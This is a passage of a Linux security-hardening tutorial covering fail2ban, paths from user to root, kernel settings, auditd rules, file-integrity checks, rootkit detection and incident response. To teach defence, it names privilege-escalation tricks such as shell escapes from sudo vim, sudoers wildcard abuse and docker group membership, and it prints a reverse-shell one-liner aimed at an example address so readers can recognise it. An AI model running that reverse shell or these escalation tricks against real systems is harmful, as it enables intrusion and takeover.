2. **The wrong messages of the journal.** Compare `Journal matches` with a real entry: `journalctl -u ssh -n 1 -o verbose` shows its fields `_SYSTEMD_UNIT` and `_COMM`.
3. **The filter does not fit the text**, for example after an update or with another log format.

A test tool answers this without waiting for an attacker:

```console
$ sudo fail2ban-regex systemd-journal sshd
...
Lines: 743 lines, 356 ignored, 1 matched, 386 missed
```

It runs the filter `sshd` over the journal. `matched` are lines that the filter understood. If it is 0 although you see failed logins, the filter does not fit.

And even when it works, it is **only an addition**. An attacker with 10,000 addresses tries each one twice, and never reaches `maxretry`. Only turning off passwords really helps.

**More about fail2ban.**

- **The port.** `port =` in a jail says which port is closed for the attacker. `ssh` means 22. If your SSH is on 2222, write `port = 2222`. Otherwise it closes the wrong door.
- **Longer for those who come back.** `bantime.increment = true` makes each ban longer than the last one. The jail `recidive` watches the log of fail2ban itself and bans addresses that were already banned several times.
- **Behind a proxy.** The web server sees only the address of the proxy. fail2ban would then ban the proxy, and with it **all** guests. Let the web server write the real address (from `X-Forwarded-For`, and only if the proxy sent it), and do the ban on the proxy.
- **Your own filter** is a file in `/etc/fail2ban/filter.d/`:

```ini
[Definition]
failregex = ^login failed for user \S+ from <HOST>$
```

`<HOST>` marks the place of the address. Write the pattern exactly, with `^` at the beginning and `$` at the end. An attacker chooses the user name, and it could be `x from 10.0.0.1`. A loose pattern would then ban an innocent address. Test it with `fail2ban-regex LOGFILE FILTERFILE`.

**Restart fail2ban, and all bans are gone?** Only for a moment. When it stops, it removes its rules from the firewall. But it remembers the bans in a small database, `/var/lib/fail2ban/fail2ban.sqlite3`. At the start, it sets those again whose time is not over.

**No date in the `failregex`.** fail2ban finds the time in a line by itself and cuts it out. Your pattern sees only the rest. So `^` is the place after the time.

**Four more things about fail2ban:**

- `sudo fail2ban-client status` without a name lists all jails that are on. `sudo fail2ban-client get sshd maxretry` shows the value that really counts.
- The files are read in this order: `jail.conf`, `jail.d/*.conf`, `jail.local`, `jail.d/*.local`. The **last** value wins. Then `sudo fail2ban-client reload`.
- `bantime = -1` locks out for ever, until you take it back by hand.
- A complete jail for a program of your own:

```ini
[shop]
enabled  = true
filter   = shop
logpath  = /var/log/shop/auth.log
port     = http,https
maxretry = 5
```

`filter = shop` means the file `/etc/fail2ban/filter.d/shop.conf`. `port` is what gets blocked, with commas between several ports.

### 6. From user to root: the usual ways

```guess
? A user may run exactly one command as root: `sudo vim /etc/motd`. Nothing else. Is this safe?
- Yes, it is only a text file
+ No, this user is as good as root
- Yes, if the password is strong
! From inside vim, you can start a shell with `:!bash`. Vim runs as root, so the shell does, too. Many harmless programs have such a back door: `less`, `find`, `tar`. This is why `sudoedit` exists.
```

```story
Now you see beans with the eyes of a thief.
What runs as root every night at 3:14? A script in Tom's home. Who may write in Tom's home? You remember the number 777. Your mouth goes dry.
**Every user on beans** could have written one line into this file. At 3:14, root would have done it, whatever it was. You look at the file for a long time. Nobody has. This time.
```

An attacker with a normal account looks for these first. So look for them yourself:

| Way to root | How to find it |
| --- | --- |
| A second account with the number 0 | `awk -F: '$3 == 0' /etc/passwd` |
| A `sudo` rule that is too wide | `sudo grep -rvE '^#\|^$' /etc/sudoers.d/` and `sudo -l -U NAME` |
| Unknown set-UID programs | `sudo find / -xdev -perm -4000 -type f` |
| Files that everybody can change | `sudo find / -xdev -type f -perm -0002` |
| Programs with capabilities | `sudo getcap -r / 2>/dev/null` |
| Membership in powerful groups | `getent group sudo docker lxd disk` |
| Passwords in files and in the history | `sudo grep -rIl 'password' /etc /opt` |

Why are these dangerous?

- **`sudo` for an editor:** in vim, `:!bash` starts a shell. This shell is root. The same is true for `less`, `find`, `tar`, `python3` and many others. [GTFOBins](https://gtfobins.github.io/) lists them.
- **A script that root runs and everybody can change:** add one line, wait for cron, and it runs as root. The **directory** must not be writable either, because a file in it can then be replaced.
- **The groups `docker` and `lxd`:** both start containers, and a container can mount `/` of the host. So membership is the same as root.
- **The group `disk`:** its members may read and write the raw disk, past all permissions of files.
- **A capability:** with `cap_setuid`, a program may change into any user. `python3` with this capability becomes root with one line.
- **A set-UID program that belongs to no package:** `dpkg -S /path` shows the package. "no path found" is a reason to look closer.

**Why no `*` in a rule?** This one looks as if it allows only nginx:

```text
webadmin ALL=(root) /usr/bin/systemctl * nginx
```

In the classic `sudo`, a `*` in the arguments also fits **spaces**, so it fits any number of words. This line matches the rule as well, because it begins with `systemctl` and ends with `nginx`:

```bash
sudo systemctl stop ssh auditd nginx        # stops two other services too
```

Even `systemctl edit nginx` is allowed. It opens an editor, and with an own `ExecStart=`, the user can run any command as root. So write each allowed command in full: `/usr/bin/systemctl restart nginx, /usr/bin/systemctl reload nginx`. (`sudo-rs` in Ubuntu 26.04 is stricter: it allows a wildcard in the arguments only as the last word.)

A safe `sudo` rule names the full path of the command **and its arguments**. It has no `*`, and the program must not
offer a shell:

```text
%deploy ALL=(root) /usr/bin/systemctl restart app.service
```

**A command in sudoers with or without arguments.** This is a trap:

| In the rule | What is allowed |
| --- | --- |
| `/usr/local/bin/deploy` | This command with **any** arguments |
| `/usr/local/bin/deploy ""` | Only without arguments |
| `/usr/local/bin/deploy --status` | Only exactly this |

**Your `chmod` is gone after an update.** You have taken the set-UID bit from a program that nobody needs. The next version of the package brings it back. Tell `dpkg` that you want it so:

```console
$ sudo dpkg-statoverride --update --add root root 0755 /usr/bin/chfn
$ dpkg-statoverride --list /usr/bin/chfn
root root 755 /usr/bin/chfn
```

The words are owner, group, mode and file. `--update` also changes the file now, not only at the next update. `sudo dpkg-statoverride --remove /usr/bin/chfn` forgets the wish. Then give back the old mode yourself, here `sudo chmod 4755 /usr/bin/chfn`. Before you do this, ask: does a normal user or a service need this program?

### 7. The kernel and mounts

Ubuntu already has good defaults. Check them instead of copying long lists from the internet:

```console
$ sudo sysctl kernel.kptr_restrict kernel.dmesg_restrict kernel.yama.ptrace_scope kernel.randomize_va_space
kernel.kptr_restrict = 1
kernel.dmesg_restrict = 1
kernel.yama.ptrace_scope = 1
kernel.randomize_va_space = 2
```

| Setting | What it does |
| --- | --- |
| `kernel.randomize_va_space` | **ASLR**, see below. Puts memory areas at random addresses. `2` is full, and `0` is off |
| `kernel.yama.ptrace_scope` | A process can only trace its own children |
| `kernel.kptr_restrict` | Hides the **addresses** of kernel functions. Normal users see only zeros |
| `kernel.dmesg_restrict` | Only root may read the kernel log, because it can contain such addresses too |
| `fs.protected_symlinks`, `protected_hardlinks` | Stop tricks with links in `/tmp` |
| `net.ipv4.conf.all.accept_redirects` | Was 1 in our test. Set it to 0 on a server |

**ASLR (address space layout randomization)** makes a whole kind of attack harder: attacks that damage memory, such as a **buffer overflow**. A program has space for 100 characters and does not check the length. The attacker sends 200. The rest writes over other memory, and with luck over the place that says where to go on. Then the attacker sends the program to a place with useful code. But for this, they must know the **address**. With ASLR, everything is somewhere else at each start:

```console
$ for i in 1 2; do grep stack /proc/self/maps; done
7ffe185ce000-7ffe185ef000 rw-p 00000000 00:00 0                          [stack]
7ffd19e5f000-7ffd19e80000 rw-p 00000000 00:00 0                          [stack]
$ for i in 1 2; do setarch -R grep stack /proc/self/maps; done
7ffffffde000-7ffffffff000 rw-p 00000000 00:00 0                          [stack]
7ffffffde000-7ffffffff000 rw-p 00000000 00:00 0                          [stack]
```

`grep` prints the place of its own stack. The first two runs have different addresses. `setarch -R` switches the randomness off for one command, and then they are the same. In plain words: the burglar has a plan of the house, but the rooms change places every night. ASLR does not repair the hole. It makes guessing necessary, and a wrong guess usually only crashes the program.

The two other settings protect the same secret for the kernel itself:

```console
$ sudo head -1 /proc/kallsyms
ffffffff95e00000 T srso_alias_untrain_ret
$ head -1 /proc/kallsyms
0000000000000000 T srso_alias_untrain_ret
```

A **redirect** is an ICMP message in which a router says: "there is a shorter way, use that one". On a normal server, nobody needs it, and an attacker in the same network can use it to lead your traffic through their machine. To keep the setting after a restart:

```bash
printf '%s\n' 'net.ipv4.conf.all.accept_redirects = 0' 'net.ipv6.conf.all.accept_redirects = 0' \
  | sudo tee /etc/sysctl.d/60-hardening.conf
sudo sysctl --system        # load all files now
```

Mount options help for places where everybody can write. `nosuid` ignores set-UID, `nodev` ignores device files,
and `noexec` does not start programs from there. `findmnt /tmp /dev/shm` shows that Ubuntu uses `nosuid,nodev`. `noexec` is only a small obstacle: `bash /tmp/script.sh` still works, because Bash starts from `/usr/bin` and only reads the file.
`noexec` on `/tmp` breaks some installers.

A web service does not need your whole system. The [systemd page](/linux/07-systemd/) shows `ProtectSystem=`,
`NoNewPrivileges=` and others. `systemd-analyze security ssh.service` gives a number for each service. SSH
has 9.6 "UNSAFE", and that is normal, because it must start shells for all users. Use the number to
improve your **own** services.

**The trick with the link in `/tmp`.** Everybody may write in `/tmp`. A program of root always writes to `/tmp/report.txt`. An attacker knows this name and creates a link with it **before**, which points to `/etc/passwd`. Root writes through the link and destroys the file. `fs.protected_symlinks = 1` stops this: in such directories, root does not follow links of other people. It is on by default. Your own scripts should still use `mktemp`.

**More switches, and what each is good for:**

| Setting | Why |
| --- | --- |
| `net.ipv4.tcp_syncookies = 1` | New guests still get in while somebody floods the server with half-open connections |
| `net.ipv4.conf.all.accept_source_route = 0` | A sender must not choose the way of its packet and so go around your filters |
| `net.ipv4.conf.all.send_redirects = 0` | Only a router needs to tell others a better way |
| `kernel.yama.ptrace_scope = 1` | A program that was broken into cannot read passwords from the memory of your other programs |
| `kernel.unprivileged_bpf_disabled` | Normal users may not load programs into the kernel (`bpf`). Mistakes in the check of such programs were a way to root |
| `kernel.modules_disabled = 1` | No more kernel modules, not even for root, **until the next restart**. It stops hidden modules of an attacker. But a USB stick or a new firewall rule may need a module, too. So load everything first |
| `fs.suid_dumpable` | `0`: no core dump of programs with special rights. `2`: only root can read it |

**Hide the processes of others.** `/proc` has the mount option `hidepid=`. With `1`, you cannot look into the processes of other users, and with `2` you do not even see them. Some programs need to see all, for example the monitoring, polkit and logind. `gid=` allows it for one group. Test it before you use it.

**Even root must not change the kernel.** This is **lockdown**, which usually comes with Secure Boot: no unsigned modules, no writing into the memory of the kernel. `cat /sys/kernel/security/lockdown` shows the state. The [boot page](/linux/10-boot/#firmware-and-boot-loader) says more.

**Faults in the CPU.** Spectre and its relatives let one program guess what is in the memory of another one. The kernel knows them and protects itself:

```console
$ grep . /sys/devices/system/cpu/vulnerabilities/*
/sys/devices/system/cpu/vulnerabilities/itlb_multihit:Not affected
/sys/devices/system/cpu/vulnerabilities/l1tf:Not affected
...
```

You want to see `Not affected` or `Mitigation: ...`, but not `Vulnerable`. The protection costs some speed. `mitigations=off` on the line of the kernel removes it. That is dangerous wherever foreign code runs or several customers share a machine.

**Data is not code: the NX bit.** The CPU can mark a piece of memory as "not executable". Linux does this for the stack and the heap. If an attacker brings their own code in through an overflow, it lies there, but the CPU refuses to run it, and the program crashes. (NX stands for *no execute*.) So attackers use code that is already there. And this is what ASLR makes hard.

**ASLR has a gap.** It can move the code of a program only if the program was built for it (**PIE**, position-independent executable). `file` tells you:

```console
$ file /usr/bin/ssh
/usr/bin/ssh: ELF 64-bit LSB pie executable, x86-64, ...
```

A program without `pie` always has its own code at the same addresses. Today's distributions build nearly everything as PIE. If you compile yourself, the options are `-fPIE -pie`.

**Microcode in a virtual machine.** The repairs for faults in the CPU come partly as *microcode*, a small update for the CPU itself. A guest cannot load it. The owner of the host must do it, so for a cloud server it is the provider.

**Why may root not write into a file in `/tmp`?** `echo x >> /tmp/data` as root says `Permission denied`, because the file belongs to Tom. The reason is `fs.protected_regular`. In a directory in which everybody may write, even root does not open the file of somebody else in this way. An attacker could have put it there under a known name, before your script came. `fs.protected_fifos` does the same for named pipes.

**What does `fs.protected_hardlinks` prevent?** A user may only make hard links to their own files, or to files that they may read **and** write, and never to set-UID programs. Without this rule, a user could keep a second name for a set-UID program with a hole. The update replaces only the first name, and the old program lives on under the second.

**`nosuid` also stops capabilities.** On a filesystem with this option, `setcap` has no effect. `getcap` still shows it, so this can cost you an hour.

### 8. Record what happens

```scene
title auid: the name that does not change with sudo
a person 0,0.6 "student" "logs in"
r crown 50,0.6 "root" "sudo bash"
f file 100,0.6 "/etc/passwd" "changed"
step `student` logs in. The kernel remembers this name for the whole session, in the field `auid`. | | hi a
step `student` becomes root. From now on, everything runs as `uid=root`. | a>r "sudo" orange | hi r
step root changes a file. In the record stands: `uid=root`, but also `auid=student`. **Now you know who it was.** | r>f "write" red | hi a,f
```

`sudo` writes a line for each command:

```console
$ sudo journalctl -t sudo -n 1 -o cat
student :  PWD=/home/student ; USER=root ; COMMAND=/usr/bin/journalctl -t sudo -n 1 -o cat
```

But after `sudo bash`, it records nothing more. The kernel itself can record more, with **auditd**
(`sudo apt install auditd`). A rule file:

```text
# /etc/audit/rules.d/50-accounts.rules
-a always,exit -F arch=b64 -F path=/etc/passwd -F perm=wa -F key=accounts
-a always,exit -F arch=b64 -F dir=/etc/sudoers.d -F perm=wa -F key=sudo-rules
```

1. `-a always,exit`: write a record at the end of each matching **system call**, the request of a program to the kernel.
2. `-F arch=b64`: 64-bit system calls.
3. `path` is one file, and `dir` a directory with everything in it.
4. `perm=wa`: only when it is **w**ritten, or its **a**ttributes are changed.
5. `key`: a word of your choice, for the search.

Many guides show the short form `-w /etc/passwd -p wa -k accounts`. It works, but `auditctl` now warns
"Old style watch rules are slower".

Load the rules, change something, and search:

```console
$ sudo augenrules --load
$ sudo auditctl -l
$ sudo useradd audit-test
$ sudo ausearch -k accounts -i
type=SYSCALL ... : arch=x86_64 syscall=rename success=yes ... auid=student uid=root ... comm=useradd exe=/usr/sbin/useradd
```

One event has several lines with the same number. This is a complete one, a little shortened:

```console
$ sudo ausearch --input-logs -k accounts -i
type=PROCTITLE msg=audit(12/23/26 03:00:11.900:2894) : proctitle=useradd audx
type=PATH msg=audit(12/23/26 03:00:11.900:2894) : item=4 name=/etc/passwd inode=52472 mode=file,644 ouid=root nametype=CREATE
type=PATH msg=audit(12/23/26 03:00:11.900:2894) : item=2 name=/etc/passwd+ inode=52472 mode=file,644 ouid=root nametype=DELETE
type=CWD msg=audit(12/23/26 03:00:11.900:2894) : cwd=/home/student
type=SYSCALL msg=audit(12/23/26 03:00:11.900:2894) : arch=x86_64 syscall=rename success=yes exit=0 ppid=11072 pid=11074 auid=student uid=root euid=root tty=(none) ses=57 comm=useradd exe=/usr/sbin/useradd key=accounts
```

| Line or field | Meaning |
| --- | --- |
| `2894` | The number of the event. Lines with the same number belong together |
| `PROCTITLE` | The complete command line |
| `PATH` | A file that was touched. `nametype` says how: `NORMAL`, `CREATE`, `DELETE`, or `PARENT` for its directory |
| `CWD` | The directory in which the program ran |
| `SYSCALL` | Which function of the kernel, and whether it worked |
| `ppid`, `pid` | The parent process, and the process itself |
| **`auid`** | Who **logged in** |
| `uid`, `euid` | As whom it ran |
| `ses` | The number of the login session. Search for all events of it with `ausearch --session 57` |
| `comm`, `exe` | The program, short and with its path |
| `key` | Your word from the rule |

Here you can also see how `useradd` works: it writes a new file `/etc/passwd+` and renames it to `/etc/passwd`. This is the [safe way to replace a file](/linux/02-files/#replace-a-file-safely).

`sudo aureport --input-logs --summary` counts everything: logins, failed logins, changes to accounts, AVCs. It is a good weekly look.

**`auid` is the important field.** It is the user who **logged in**, and it does not change with `sudo` or `su`.
So `uid=root auid=student` means: student did this as root. `-i` translates numbers into names. In a script or
a cron job, add `--input-logs`, because `ausearch` otherwise reads from standard input.

**Record every command that runs as root.** This closes the gap of `sudo bash`:

```text
# /etc/audit/rules.d/60-rootcmd.rules
-a always,exit -F arch=b64 -S execve -F euid=0 -F auid>=1000 -F auid!=unset -F key=rootcmd
-a always,exit -F arch=b32 -S execve -F euid=0 -F auid>=1000 -F auid!=unset -F key=rootcmd
```

- Why two lines? A 64-bit Linux can also run old 32-bit programs (`b32`), and they use other numbers for their calls. With only the first line, an attacker brings a 32-bit program, and nothing is recorded.

- `-S execve`: only this system call. It starts a program.
- `euid=0`: the program runs as root.
- `auid>=1000`: the person who logged in is a normal user, not a service.
- `auid!=unset`: leave out services that nobody logged in for. For them, `auid` is not set, and the kernel stores this as a very large number.

```console
$ sudo ausearch -k rootcmd -ts recent --format text | tail -1
At 04:42:19 12/23/26 student, acting as root, successfully executed /usr/bin/cp
```

`--format text` writes one sentence for each event. With `-i`, the line `EXECVE` shows the program with all its arguments (`a0`, `a1`, ...). Passwords on the command line are recorded too, so protect these logs. It does **not** record what somebody types inside an editor or in Python.

Be careful with rules for very frequent calls. One package update or one build starts thousands of programs, and each one makes about five lines. Such rules make the system slower and hide what matters. Try it on one machine for a day, and look at the size of `/var/log/audit/`.

**Stop root from switching the recording off.** An attacker with root would first delete the rules: `auditctl -D`. Put this line at the **end** of the last file, for example `/etc/audit/rules.d/99-finalize.rules`:

```text
-e 2
```

`-e 1` is on, `-e 0` is off, and `-e 2` means "on, and **locked**". From then on, nobody can change the rules, not even root. Only a restart opens the lock, and a restart is easy to notice. It must be the last line, because nothing after it is accepted. `sudo auditctl -s` shows `enabled 2`. Do this only when your rules are finished. The log files are a separate matter: root can still delete them.

**Send logs to another machine.** An attacker with root can delete all local logs. The
[logs page](/linux/08-logs/) shows how.

**An exception must stand first.** Audit rules are read in order, and the first match decides. So a rule `-a never,exit ...` for a loud program must be **above** the general `always` rule.

**What if the disk is full?** `/etc/audit/auditd.conf` decides:

| Line | When |
| --- | --- |
| `max_log_file_action` | One file has reached its size |
| `space_left_action` | Space is getting short: a warning, for example by mail |
| `admin_space_left_action` | It is almost gone |
| `disk_full_action` | It is full |

The possible answers: `ROTATE` throws away the oldest entries. `SUSPEND` records nothing new. `HALT` switches the machine off. That sounds crazy, but for some banks "no record" is worse than "no server".

**Are entries lost?** `sudo auditctl -s` shows `lost`. If it grows, events come faster than they can be written. Make the rules narrower, or make the queue longer with `-b 8192` in the rules.

**There are no rules, and the log is still full.** `sudo auditctl -l` says `No rules`, but `audit.log` contains `USER_LOGIN`, `USER_AUTH` and `USER_CMD`. Trusted programs such as sshd, PAM, sudo and systemd send these messages themselves. You need rules only for files and for calls to the kernel.

**Record only what was refused.** Who tries to open files that are forbidden?

```text
# /etc/audit/rules.d/70-denied.rules
-a always,exit -F arch=b64 -S open,openat -F exit=-EACCES -F auid>=1000 -F auid!=unset -F key=denied
-a always,exit -F arch=b64 -S open,openat -F exit=-EPERM -F auid>=1000 -F auid!=unset -F key=denied
```

`exit=` compares the result of the call. `-EACCES` is `Permission denied`, and `-EPERM` is `Operation not permitted`. Two lines are necessary, because all conditions in one line must be true at the same time.

**Rules for reading and for kernel modules:**

| Rule | What it records |
| --- | --- |
| `-F perm=rwa` | `r` read, `w` write, `x` execute, `a` change owner or mode. For secret files, also record `r` |
| `-a always,exit -F arch=b64 -F dir=/var/lib/postgresql -F perm=rwa -F uid!=999 -F key=db` | Everybody who touches the files of the database, **except** the database itself (here, its number is 999) |
| `-a always,exit -F arch=b64 -S init_module,finit_module,delete_module -F key=modules` | Kernel modules that are loaded or removed |

Never use `-S all` for a busy program. It stands nearly still then.

**How far back does it go?** In `/etc/audit/auditd.conf`, `max_log_file = 8` is the size of a file in MB, and `num_logs = 5` is how many are kept. Together, this is 40 MB, on a busy server only some hours. Raise both, or send the records to another machine.

**On Red Hat, `systemctl restart auditd` is refused** on purpose (`may be requested by dependency only`). Otherwise, an attacker could simply stop it. After a change of the file, use `sudo service auditd restart`.

**Record whole sessions.** The classic sudo can do it: `Defaults log_output` in the sudoers file, and `sudo sudoreplay ID` plays the session like a film. It also works for `sudo -i`. (`sudo sudoreplay -l` lists them.) sudo-rs in Ubuntu 26.04 does not have it.

### 9. Has a file changed?

For files of packages, the package knows the checksum:

```bash
sudo dpkg --verify
```

No output is good. This is a changed file:

```console
$ sudo dpkg --verify fail2ban
??5?????? c /etc/fail2ban/fail2ban.conf
```

Nine places stand for nine tests. `dpkg` really does only one of them, the checksum, at place 3: `5` means that the content is different, `.` that it is the same, and `?` that it was not tested. The `c` marks a configuration file. There, a change is normal. A file that is gone shows the word `missing`. A `5` for a file in `/usr/bin` is an alarm.

**The limit:** the checksums are stored on the same machine, in `/var/lib/dpkg/info/`. Somebody with root can change them too. So a good result after a break-in proves nothing.

For everything else, **AIDE** (`sudo apt install aide`) stores a database of checksums and compares it later:

```bash
sudo aideinit                                            # build the database, takes minutes
sudo aide --check --config=/etc/aide/aide.conf           # compare
```

We tested it with a small directory: one new file, and one changed file:

```text
Added entries:
f++++++++++++++++++: /tmp/ad/w/new

Changed entries:
d > ... mc.. .. .  : /tmp/ad/w
f > ... mc..H.. .  : /tmp/ad/w/f

File: /tmp/ad/w/f
 Size      : 2                                | 4
 Mtime     : 2026-12-23 04:42:41 +0000        | 2026-12-23 04:42:42 +0000
 SHA3-256  : vlIVq/cjM6c7mS2v30q1mIS5SEUuABXP | 0QaP6IdHSP6bRYcVVSftwu9xY+jjYk+6
```

| Sign | Meaning |
| --- | --- |
| `f`, `d` | File, directory |
| `+++` | New. `---` means deleted |
| `>` or `<` | Larger or smaller than before |
| `m`, `c` | The time of the last change (mtime), and of the last change of the inode (ctime) |
| `H` | The checksum is different, so the content has changed |

Below that, the report shows the old value on the left and the new one on the right.

**After a planned change,** such as an update, make a new database. Otherwise, everyone ignores the report after a week:

```bash
sudo aide --update --config=/etc/aide/aide.conf      # compare, and write a new database
sudo mv /var/lib/aide/aide.db.new /var/lib/aide/aide.db
```

Read the report of `--update` before the second command. The database must also be stored **outside** the server, because an attacker with root would simply update it. Copy `aide.db` to another machine. To check, bring it back and compare.

**When `ls` and `ps` lie.** An outside firewall sees a connection to a strange address, but `ss`, `ps` and `ls` show nothing. Then look at this file. On a healthy machine, it normally does not exist:

```console
$ cat /etc/ld.so.preload
cat: /etc/ld.so.preload: No such file or directory
```

Some background: most programs do not contain all of their code. When they start, they load finished parts from **libraries**. This file names a library that **every** program on the machine must load **before** all others. If two libraries have a function with the same name, the first one wins. The library of an attacker has its own version of the function that reads directories. It calls the real one, and takes its own files and processes out of the answer. `ls` and `ps` are not changed at all, so their checksums are correct. They are only told a wrong answer.

Software that hides an attacker who is already root is called a **rootkit**:

| Kind of rootkit | Who lies | How to see through it |
| --- | --- | --- |
| Library in `/etc/ld.so.preload` | A library, so a part **outside** the kernel | A **static** program such as `busybox` has all of its code inside itself and does not load any library. It asks the kernel itself and shows the truth. Does `busybox ps` show more than `ps`? |
| Module in the **kernel** | The kernel | Static programs get the wrong answer too, because they ask the same kernel. Nothing on this machine can be trusted. Examine the disk on another machine, or an image of the memory, and compare with what the network saw |

We tried this with a small library that answers the question "who am I?" always with 4242: a normal program believed it, and a static one ignored it. The next page, [How Linux fits together](/linux/21-how-linux-works/#libraries-code-that-programs-share), shows the experiment with the normal program. A library in this file that belongs to no package (`dpkg -S PATH`) is an attack until the opposite is proven. Go to [section 11](#11-when-it-has-already-happened).

**What does AIDE look at?** Its configuration says it. There are two kinds of lines that matter most:

```text
/etc   NORMAL
!/etc/mtab
```

The first one: check everything that begins with `/etc`, with the set of tests named `NORMAL`. The second one, with `!`, excludes. Be careful: `!/usr` takes away everything that **begins** with it, also `/usr/bin`. There, an attacker would be happy. Exclude only small places that change all the time. (The names of the sets differ. They are defined in the same configuration.)

**Two more searchers.** `rkhunter` and `chkrootkit` look for traces of known root kits. `sudo rkhunter --propupd` remembers the present state (do it only on a clean machine, and after each planned update), and `sudo rkhunter --check --sk` looks (`--sk` does not wait for a key). Expect many false alarms. And they run on the machine that may be lying to them.

**A virus scanner for Linux?** `clamav` finds mainly viruses for **Windows**. This is useful on mail servers and file servers. On Ubuntu, the service `clamav-freshclam` loads the newest list by itself (`systemctl status clamav-freshclam`). If you call `sudo freshclam` by hand at the same time, it complains that its log is locked. `clamscan -r -i /srv/upload` searches. `-r` is for all directories, and `-i` prints only infected files.

**Who watches what?**

| Tool | Looks at |
| --- | --- |
| AIDE, `rpm -V` | Files on this machine |
| fail2ban | Logs |
| Snort, Suricata | Packets in the network |
| OpenVAS (Greenbone) | Machines from outside: which known holes do they have? |

**Check at every read: dm-verity.** The system partition is read-only. For each block, there is a checksum, and the checksums have checksums again, up to one single number that is signed. The kernel checks each block when it reads it. A changed block gives an input/output error. Such systems cannot be updated file by file. They get a whole new image, and start from it. Android phones work this way.

### 10. Standards

The **CIS Benchmark** for Ubuntu is a list of several hundred checks, each with a reason. Level 1 is meant to
break nothing, and level 2 is stricter. `sudo apt install lynis` and `sudo lynis audit system` give a quick free
report. *(Not tested here.)*

Do not apply all of it blindly. For each point, decide: apply it, or write down why not. Put the result into
Ansible or an image, so that the next server has it from the start.

**When a server slowly changes.** Somebody repairs something by hand, and somebody else does it on another server. After a year, no two servers are the same. This is called **configuration drift**. Tools such as Ansible hold the wanted state in files. A dry run shows the difference before it changes anything:

```bash
ansible-playbook --check --diff site.yml
```

`--check` changes nothing, and `--diff` shows the lines. Look at it first: perhaps the change by hand was important, and the tool would remove it.

**A program that checks the list: OpenSCAP.** On Red Hat:

```bash
sudo dnf install openscap-scanner scap-security-guide
F=/usr/share/xml/scap/ssg/content/ssg-rhel10-ds.xml
oscap info $F                                                    # which profiles are there?
sudo oscap xccdf eval --profile cis --report report.html $F      # check, and write a page
```

The page shows each rule with `pass`, `fail` or `notapplicable`. With `--remediate`, it changes the system by itself. Use this only on a test machine, because it may switch off things that you need. *We did not run it.*

### 11. When it has already happened

```boxes
title The first hour. The order is important
row
seg 1 Breathe | do not switch it off | blue
seg 2 Save | memory first | green
seg 3 Isolate | network off | orange
seg 4 Ask | how did they get in? | purple
seg 5 Build new | do not clean up | red
```

There is one exception: if data is leaving **right now**, isolate first.

1. **Do not switch it off, and do not clean up.** Memory and open connections are evidence, and they are gone after a restart. The memory also holds what is nowhere on the disk in readable form: passwords, the keys of open encrypted disks, and the commands of an attacker who left no files.
2. **Save what disappears first.** For a virtual machine, take a snapshot **with memory**, from the outside. This keeps everything: processes, connections, and even programs that were deleted from the disk.
3. **Isolate it:** block the network with the firewall in front of it, or with the security group. Afterwards, check that the open connections are really dead. A firewall that remembers connections may let the old ones continue. The security groups of AWS do this: the documentation says that tracked connections are not interrupted at once when you change a rule. There, a **network ACL** cuts them. Connections are evidence too, so this comes after step 2. If data is leaving right now, isolate first.
4. **Tell the others**, as your company plans it. There are legal deadlines for personal data.
5. **Copy the rest:** a snapshot of the disk, and the logs from the **other** machine. If you had no snapshot with memory, collect from the inside: `ss -tanp`, `ps auxf`, `ls -l /proc/*/exe`. But an attacker with root may have changed exactly these programs, so that they hide something. Bring your own: a USB stick or a disk that is mounted read-only, with a static `busybox` (one file that needs no libraries of the server). Send the output to another machine (`... | ssh evidence 'cat > web1-ss.txt'`), and treat it as a hint, not as proof. Examine the copy of the disk on another, clean machine.

   **A copy that can be used as evidence.** `cp -a` is not enough: it copies files. Deleted files and the free space are not in it, and each file gets a new time of its last change of the inode (`ctime`). You need every **block**:

   1. Attach the disk to another machine, read-only. Investigators use a **write blocker**, a small device that lets no write command through.
   2. Copy it: `sudo dd if=/dev/sdX of=disk.img bs=4M status=progress`. If the disk has read errors, `dd` stops. Then take `ddrescue` (package `gddrescue`): `sudo ddrescue /dev/sdX disk.img disk.map`. It goes on after an error, tries the bad places again, and writes into `disk.map` what is missing.
   3. Take a checksum of the original and of the copy. They must be the same: `sudo sha256sum /dev/sdX disk.img`. (Many guides add `conv=noerror,sync` to `dd`. We tried it: `sync` filled the last block with zeros, the image became longer than the disk, and the checksum was different.) If a disk has errors, its own checksum is not reliable. Then note the one of the image.
   4. Write down who had the disk, when, and what was done. This list is the **chain of custody**. Without it, somebody can say that the evidence was changed.
   5. Work only on a second copy of the image.

   **Look inside without changing it.** `mount -o ro` is **not** enough. We tried it with an image of a machine that was not shut down cleanly:

   ```console
   $ sha256sum d.img | cut -c1-16
   727ce250a509631f
   $ L=$(sudo losetup -f --show d.img)
   $ sudo mount -o ro $L /mnt/a; sudo umount /mnt/a
   $ sha256sum d.img | cut -c1-16
   efab13dc7be7954a
   $ sudo dmesg | tail -3 | head -1
   EXT4-fs (loop0): write access will be enabled during recovery
   ```

   The checksum is different. Read-only counts for you, but the filesystem first repaired itself from its journal. This way changes nothing:

   ```console
   $ L=$(sudo losetup -r -f --show copy.img)
   $ sudo mount -o ro,noload $L /mnt/a
   ```

   `losetup -r` makes the device itself read-only, and `noload` tells ext4 to leave the journal alone. For XFS, the option is `norecovery`. After this, our checksum was still `727ce250a509631f`.

6. **Look for ways back in:** new accounts, `authorized_keys`, cron, timers, systemd units, set-UID files.
7. **Change every secret** that was on the machine: keys, tokens, passwords of databases.
8. **Build a new server.** You can never be sure that a machine with a foreign root is clean.
9. Find the first door, and close it everywhere.

**What may move to the new server?** Only **data** that you have checked, best from a backup that is older than the break-in. Configuration only after you have read it line by line. **No** programs and no scripts. Install them fresh.

**Signs of a known attack (IOC).** After a big attack, experts publish its traces: checksums of files, addresses, file names. Each is an *indicator of compromise*. Search for them:

```bash
sudo find / -xdev -type f -exec sha256sum {} + | grep -i -F -f bad-hashes.txt
sudo journalctl --since "30 days ago" | grep -F -f bad-addresses.txt
```

`grep -f FILE` takes all lines of the file as patterns, `-F` takes them as plain text, and `-i` ignores large and small letters. The file must have no empty line, because this fits everything. `-xdev` stays on one filesystem, so repeat the command for `/home` or `/var` if they are separate. The search reads every file completely, and this takes a long time. If you find nothing, this does not prove that you are clean.

**One line that you should recognise:**

```text
bash -i >& /dev/tcp/198.51.100.7/443 0>&1
```

This is a **reverse shell**. The server calls the attacker, and gives them a shell. `bash -i` is a shell for typing. `/dev/tcp/ADDRESS/PORT` is a trick of Bash: it opens a network connection. All three channels go through it. Rules against connections from outside do not help, because this one goes **out**. The port 443 was chosen because it is nearly always open and looks like normal web traffic. The attacker has the rights of the service. So a service without `User=` gives away root.

